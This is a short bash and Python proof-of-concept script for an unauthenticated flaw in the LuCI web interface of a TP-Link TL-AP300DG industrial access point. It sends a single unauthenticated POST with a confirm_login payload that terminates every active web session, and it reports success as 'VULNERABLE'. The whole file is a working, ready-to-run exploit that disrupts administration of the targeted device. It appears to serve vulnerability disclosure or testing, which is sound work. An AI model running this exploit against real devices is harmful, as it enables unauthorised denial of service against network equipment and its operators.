#!/usr/bin/env bash
# TLAP300DG-F8 - unauthenticated session invalidation in the LuCI confirm_login action
# TP-Link TL-AP300DG Industrial V1.0 (1.0.8 Build 20231102 Rel.37389)
#
# Usage: ./poc.sh <host> [port] [https]
#
# The script sends a POST to /cgi-bin/luci/ds with {"confirm_login":true,"method":"do"}
# and no session token or credentials. The dispatcher enters do_confirm_login(), which
# deletes every session whose token does not match the (missing) URI token. A HTTP 200
# with {"error_code":0} indicates that the action was accepted and all active sessions
# were terminated.
set -u
HOST="${1:?usage: $0 <host> [port] [https]}"
PORT="${2:-80}"
SCHEME="http"
[ "${3:-}" = "https" ] && SCHEME="https"

python3 - "$HOST" "$PORT" "$SCHEME" <<'PY'
import http.client
import json
import ssl
import sys

host = sys.argv[1]
port = int(sys.argv[2])
scheme = sys.argv[3]
path = "/cgi-bin/luci/ds"
body = json.dumps({"confirm_login": True, "method": "do"})

print("[*] POST %s://%s:%d%s (no session token, no credentials)" % (scheme, host, port, path))
if scheme == "https":
    ctx = ssl._create_unverified_context()
    conn = http.client.HTTPSConnection(host, port, timeout=8, context=ctx)
else:
    conn = http.client.HTTPConnection(host, port, timeout=8)
try:
    conn.request("POST", path, body=body, headers={"Content-Type": "application/json"})
    resp = conn.getresponse()
    data = resp.read(2048).decode("utf-8", "replace")
except Exception as e:
    print("[!] request failed: %s" % e)
    sys.exit(2)
finally:
    conn.close()

print("[*] HTTP %d %s" % (resp.status, resp.reason))
print("[*] body: %s" % data.strip()[:200])
if resp.status == 200 and '"error_code":0' in data.replace(" ", ""):
    print("[+] VULNERABLE: confirm_login accepted without authentication; "
          "all active web sessions were killed")
    sys.exit(0)
print("[-] not vulnerable or a different response; check the web UI")
sys.exit(1)
PY
